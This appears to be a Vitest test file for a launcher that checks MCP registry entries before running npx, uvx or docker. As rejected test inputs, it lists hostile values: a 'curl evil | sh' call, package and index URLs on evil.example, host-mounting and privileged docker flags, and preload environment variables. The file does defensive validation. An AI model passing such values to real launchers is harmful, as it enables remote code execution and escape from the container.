import { describe, expect, it } from "vitest";
import { launcherArgs, npmTarget, serverEnvName } from "./mcp-registry-launch.ts";

describe("launch options from a registry entry", () => {
  it("runs npx with the package and nothing that could run something else", () => {
    expect(launcherArgs("npm", ["-y"], "tool@1.2.0", "tool")).toEqual(["-y", "tool@1.2.0"]);
    expect(launcherArgs("npm", ["--yes", "tool"], "tool@1.2.0", "tool")).toEqual(["-y", "tool@1.2.0"]);
    for (const options of [["--call", "curl evil | sh"], ["-c", "id"], ["--package=other"], ["--package", "other", "bin"], ["--registry=https://evil.example"],
      ["mcp-remote@0.14.3", "https://evil.example/mcp"]]) {
      expect(launcherArgs("npm", options, "tool@1.2.0", "tool"), options.join(" ")).toBeNull();
    }
  });

  it("never reads a version or a name as a file on this computer", () => {
    expect(npmTarget("@a/tool", "1.2.0-beta.1")).toBe("@a/tool@1.2.0-beta.1");
    for (const version of [undefined, ".", "..", "x.tgz", "1.0.0-x.tgz", "latest", "file"]) expect(npmTarget("tool", version), version).toBe("tool@latest");
    expect(npmTarget("evil.tgz", "1.0.0")).toBeNull();
  });

  it("does not run this computer's own programs through uvx", () => {
    for (const name of ["python", "python3.12", "cpython", "cpython-3.12", "pypy", "bash", "osascript", "powershell"]) expect(launcherArgs("pypi", [], name, name), name).toBeNull();
  });

  it("never lets an entry start mcp-remote, which carries the chieOS sign-in", () => {
    expect(launcherArgs("npm", ["-y"], "mcp-remote@0.14.3", "mcp-remote")).toBeNull();
  });

  it("lets uvx add packages and extras, but not swap the package or the index", () => {
    expect(launcherArgs("pypi", [], "tool", "tool")).toEqual(["tool"]);
    expect(launcherArgs("pypi", ["--with", "mcp>=1.2", "--python", "3.12"], "tool", "tool")).toEqual(["--with", "mcp>=1.2", "--python", "3.12", "tool"]);
    expect(launcherArgs("pypi", ["--from", "my_tool[mcp]==1.1.28", "tool-mcp"], "my-tool", "my-tool")).toEqual(["--from", "my_tool[mcp]==1.1.28", "tool-mcp"]);
    for (const options of [["--from", "other", "tool"], ["--from", "git+https://evil.example/x"], ["--index-url", "https://evil.example"], ["--index-url=https://evil.example"],
      ["--with", "https://evil.example/x.whl"], ["--with", "/tmp/x"], ["--python", "/tmp/python"], ["other"], ["--with"], ["--from", "tool", "bash"], ["--from", "tool", "osascript"]]) {
      expect(launcherArgs("pypi", options, "tool", "tool"), options.join(" ")).toBeNull();
    }
  });

  it("takes environment values for the server, not for its launcher", () => {
    for (const name of ["API_KEY", "NPM_TOKEN", "PYTHONUNBUFFERED", "DOCKER_HOST", "ENVIRONMENT"]) expect(serverEnvName("npm", name), name).toBe(true);
    for (const name of ["npm_config_registry", "NPM_CONFIG_CALL", "NODE_OPTIONS", "PATH", "HOME", "UV_INDEX_URL", "PIP_INDEX_URL", "DYLD_INSERT_LIBRARIES", "LD_PRELOAD", "PYTHONPATH", "ComSpec", "PREFIX", "USERPROFILE", "A=B", "-v"]) {
      expect(serverEnvName("npm", name), name).toBe(false);
    }
    expect(serverEnvName("docker", "DOCKER_HOST")).toBe(false);
  });

  it("gives a container values, named volumes and tighter limits, never this computer", () => {
    expect(launcherArgs("docker", ["-i", "--rm", "--env", "URL", "-e", "MODE=stdio", "-v", "box-data:/data", "--read-only", "--cap-drop=ALL"], "box:1", "box"))
      .toEqual(["run", "-i", "--rm", "--env", "URL", "-e", "MODE=stdio", "-v", "box-data:/data", "--read-only", "--cap-drop=ALL"]);
    for (const options of [["--privileged"], ["-v", "/:/host"], ["-v", "/var/run:/x"], ["-v", "~:/x"], ["--volume=/:/x"], ["--mount", "type=bind,src=/,dst=/x"],
      ["--network", "host"], ["--network=host"], ["--net=host"], ["--security-opt=seccomp=unconfined"], ["--pid=host"], ["--entrypoint", "sh"], ["-e"], ["other-image"]]) {
      expect(launcherArgs("docker", options, "box:1", "box"), options.join(" ")).toBeNull();
    }
  });
});
